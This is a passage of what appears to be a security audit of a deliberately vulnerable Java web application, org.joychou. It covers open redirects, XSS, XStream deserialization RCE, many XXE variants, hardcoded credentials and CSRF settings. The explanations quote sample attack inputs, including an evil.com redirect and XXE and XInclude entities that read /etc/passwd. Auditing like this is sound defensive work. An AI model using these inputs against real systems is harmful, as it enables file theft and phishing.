**Note on `spel_sec` (line 48–53):** This endpoint correctly uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which restricts type references and method invocations, preventing the above attacks. It is **not** vulnerable.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring `redirect:` prefix

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation. An attacker can supply an arbitrary external URL (e.g., `?url=https://evil.com`) and the server will issue a redirect to that site. This can be used in phishing attacks to lend credibility (the link originates from a trusted domain) or to steal credentials on a spoofed login page.

---

### [HIGH] Open Redirect via `response.setHeader("Location", ...)`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
@RequestMapping("/setHeader")
@ResponseBody
public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
    response.setHeader("Location", url);
}
```
- **Explanation**: The user-supplied `url` parameter is set directly as the `Location` header with no validation or whitelist check. An attacker can craft a link to this endpoint with an arbitrary external URL, causing a 301 redirect to a malicious site. The 301 status makes this especially dangerous because browsers will cache the redirect permanently.

---

### [HIGH] Open Redirect via `response.sendRedirect()`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
@RequestMapping("/sendRedirect")
@ResponseBody
public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
    String url = request.getParameter("url");
    response.sendRedirect(url); // 302 redirect
}
```
- **Explanation**: The `url` parameter is passed directly to `response.sendRedirect()` without any validation. An attacker can redirect users to an arbitrary external site. This is a classic open redirect that can be leveraged for phishing, token theft (if the redirect URL is used post-login), or bypassing security controls that trust the domain.

---

### [MEDIUM] Path Traversal via `RequestDispatcher.forward()`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-22
- **Evidence**:
```java
@RequestMapping("/forward")
@ResponseBody
public static void forward(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    RequestDispatcher rd = request.getRequestDispatcher(url);
    try {
        rd.forward(request, response);
    } catch (Exception e) {
        e.printStackTrace();
    }
}
```
- **Explanation**: The `url` parameter is passed directly to `request.getRequestDispatcher()` without sanitization. While the Servlet specification normalizes paths, an attacker may still use path traversal sequences (e.g., `?url=/../WEB-INF/web.xml`) or access internal application resources that were not intended to be reachable. Depending on the container and configuration, this could lead to information disclosure or access to protected internal endpoints.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `reflect` method takes the `xss` request parameter and returns it directly in the HTTP response without any sanitization or output encoding. An attacker can craft a URL with a malicious JavaScript payload (e.g., `?xss=<script>...</script>`) which will be executed in the victim's browser.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: The `store` method accepts user input and stores it directly into a cookie without validation or encoding. While this sets the cookie, the vulnerability is fully realized in the `show` method (lines 55-59) which reads this cookie and returns it to the browser unsanitized. This allows an attacker to inject persistent scripts that execute for any user visiting the `/stored/show` endpoint.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Remote Code Execution via Unsafe XStream Deserialization

- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The `/xstream` endpoint reads the raw HTTP request body and deserializes it using XStream after explicitly granting `AnyTypePermission.ANY`, which disables all type-restriction protections. An attacker can send a crafted XML payload that instantiates arbitrary Java classes (e.g., `ProcessBuilder`, `java.lang.Runtime`, or known gadget-chain classes like `EventHandler`/`InvocationHandler`) to achieve **Remote Code Execution** on the server. Because `AnyTypePermission.ANY` is used, even patched versions of XStream (≥1.4.11) are vulnerable, as the permission system is explicitly overridden. The attacker only needs to set `Content-Type: application/xml` and supply a malicious serialized object graph in the request body.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) Injection via XMLReader

- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `XMLReader` is created and used to parse user-supplied XML without disabling external entity processing. An attacker can submit a crafted XML payload with a `<!DOCTYPE>` declaration containing external entities to read local files (e.g., `/etc/passwd`), perform SSRF, or cause a denial of service via entity expansion (billion laughs attack).

---

### [CRITICAL] XML External Entity (XXE) Injection via SAXBuilder (JDOM2)

- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The JDOM2 `SAXBuilder` is instantiated with default settings, which allow external entity resolution. An attacker can inject a malicious XML payload with external entity references to exfiltrate server-side data or perform SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection via SAXReader (dom4j)

- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The dom4j `SAXReader` is used without disabling DTDs or external entities. An attacker can supply a malicious XML document with external entity declarations to read arbitrary files from the server or perform server-side request forgery.

---

### [CRITICAL] XML External Entity (XXE) Injection via SAXParser

- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is created with default settings that permit external entity resolution. An attacker can exploit this by sending XML with external entity references to read sensitive files or perform SSRF attacks against internal services.

---

### [CRITICAL] XML External Entity (XXE) Injection via Apache Commons Digester

- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The Apache Commons Digester is used without disabling external entities. An attacker can submit crafted XML with external entity declarations to read local files or perform SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection via DocumentBuilder with Data Exfiltration

- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml

// 遍历xml节点name和value
StringBuilder buf = new StringBuilder();
NodeList rootNodeList = document.getChildNodes();
for (int i = 0; i < rootNodeList.getLength(); i++) {
    Node rootNode = rootNodeList.item(i);
    NodeList child = rootNode.getChildNodes();
    for (int j = 0; j < child.getLength(); j++) {
        Node node = child.item(j);
        buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
    }
}
return buf.toString();
```
- **Explanation**: The `DocumentBuilderFactory` is used with default settings (external entities enabled), and the parsed content is directly returned to the user. This is a **non-blind XXE** vulnerability — an attacker can read arbitrary files from the server and receive the content directly in the HTTP response, making exploitation trivial.

---

### [CRITICAL] XML External Entity (XXE) Injection via DocumentBuilder with XInclude

- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities. An attacker can use XInclude directives (e.g., `<xi:include href="file:///etc/passwd"/>`) to include arbitrary files from the server. The parsed content is processed and returned, enabling data exfiltration.

---

### [CRITICAL] XML External Entity (XXE) Injection via SAXParserFactory-derived XMLReader

- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from `SAXParserFactory` is used without any security features configured. An attacker can exploit this with external entity payloads to read files or perform SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection via DocumentHelper.parseText

- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The `DocumentHelper.parseText()` method from dom4j (versions < 2.1.1) parses XML with external entities enabled by default. An attacker can submit XML with external entity declarations to read server files or perform SSRF. The comment in the code itself acknowledges this vulnerability.

---

### [HIGH] XML External Entity (XXE) Injection via XMLBeam / CVE-2018-1259

- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    }catch (Exception e){
        e.printStackTrace();
        return ResponseEntity.ok("error");
    }
}
```
- **Explanation**: This endpoint uses Spring's `@RequestBody` with XMLBeam's `@XBRead` annotation to deserialize XML. When the `Content-Type` is set to `application/xml`, Spring's `MappingJackson2XmlHttpMessageConverter` (or the underlying XML parser) may process external entities. This is CVE-2018-1259 — an attacker can send a crafted XML request body with external entity references to read files or perform SSRF, and the extracted value is reflected in the response via `user.getUserName()`.

---

### [MEDIUM] Information Disclosure via Exception Details in Response

- **File**: `src/main/java/org/joychou/controller/XXE.java:259`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: In the `DocumentBuilderVuln` method, the full exception string (which may include internal file paths, class names, and stack trace information) is returned directly to the user in the HTTP response. This leaks sensitive implementation details that aid further attacks.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [CRITICAL] XML External Entity (XXE) Injection via OOXML File Upload

- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    @ResponseBody
    public String ooxml_xxe(MultipartFile file) throws IOException {
        XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application accepts a user-uploaded `.xlsx` (OOXML) file and parses it using `XSSFWorkbook` from Apache POI. If the `poi-ooxml` dependency is version 3.10 or below (as noted in the code comments), the underlying XML parser processes external entity references within the OOXML file's internal XML structure. An attacker can craft a malicious `.xlsx` file containing XXE payloads (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) to read arbitrary files from the server, perform Server-Side Request Forgery (SSRF), or cause a Denial of Service. The extracted data is then returned directly to the attacker via the `sbResult.toString()` response.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via xlsx-streamer library processing untrusted file upload

- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The application accepts a user-uploaded `.xlsx` file and parses it using the `xlsx-streamer` library (`StreamingReader.builder().open(...)`) without any XML External Entity (XXE) protections. A `.xlsx` file is internally a ZIP archive containing XML files (e.g., `xl/workbook.xml`). An attacker can craft a malicious `.xlsx` file with an embedded XXE payload in one of its XML components. When the vulnerable version of `xlsx-streamer` (below 2.1.0) parses this file, it processes the external entity reference, allowing the attacker to:

1. **Read arbitrary files** from the server (e.g., `/etc/passwd`, application config files, private keys) by referencing them via `SYSTEM` entities.
2. **Perform Server-Side Request Forgery (SSRF)** by referencing internal network resources.
3. **Cause Denial of Service** via entity expansion attacks (e.g., the "Billion Laughs" attack).

The fix, as noted in the code comments, is to upgrade `xlsx-streamer` to version 2.1.0 or above, which disables external entity processing.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded Credentials in Source Code

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
    auth
            .inMemoryAuthentication()
            .withUser("joychou").password("joychou123").roles("USER").and()
            .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded directly in the source code. Anyone with access to the repository or the ability to decompile the deployed artifact can extract these credentials. The `admin` account grants `ADMIN` role, giving full administrative access. These credentials cannot be rotated without a code change and redeployment.

---

### [HIGH] Plaintext Password Storage Without Encoding

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-256
- **Evidence**:
```java
    auth
            .inMemoryAuthentication()
            .withUser("joychou").password("joychou123").roles("USER").and()
            .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: No `PasswordEncoder` is configured (e.g., `BCryptPasswordEncoder`). Spring Security will either fail to start or, depending on the version, compare passwords in plaintext. This means passwords are stored and compared without any hashing, making them trivially readable from memory dumps, debug output, or configuration inspection.

---

### [MEDIUM] CORS Origin Whitelist Entry Missing Scheme

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-346
- **Evidence**:
```java
    ArrayList<String> allowOrigins = new ArrayList<>();
    allowOrigins.add("joychou.org");
    allowOrigins.add("https://test.joychou.me");
```
- **Explanation**: The origin `"joychou.org"` is added without a URI scheme (`https://` or `http://`). Per the CORS specification, the `Origin` header always includes a scheme. This entry will never match a legitimate browser request, silently breaking intended cross-origin access. If a future Spring version or proxy normalizes this to a wildcard-like match, it could inadvertently allow untrusted origins.

---

### [MEDIUM] CSRF Protection Disabled by Default

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
    @Value("${joychou.security.csrf.enabled}")
    private Boolean csrfEnabled = false;
```
- **Explanation**: The `csrfEnabled` field defaults to `false`. If the property `joychou.security.csrf.enabled` is missing from the configuration, the `@Value` injection may fail or the field retains its default, leaving CSRF protection entirely disabled. All state-changing POST requests would then be vulnerable to cross-site request forgery attacks.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configurator Exposes Logback Configuration Remotely

- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16 (Configuration)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers the Logback context in the JVM's MBean server, allowing anyone with JMX access to modify logging configuration at runtime. An attacker with JMX connectivity can: (1) set log level to `DEBUG`/`TRACE` to exfiltrate sensitive data (credentials, tokens, PII) through verbose logs, (2) redirect log output to arbitrary files or appenders, potentially overwriting sensitive files, or (3) disable logging entirely to cover their tracks. While JMX is not exposed by default, in containerized/cloud environments or misconfigured deployments where the JMX port is reachable, this becomes exploitable.
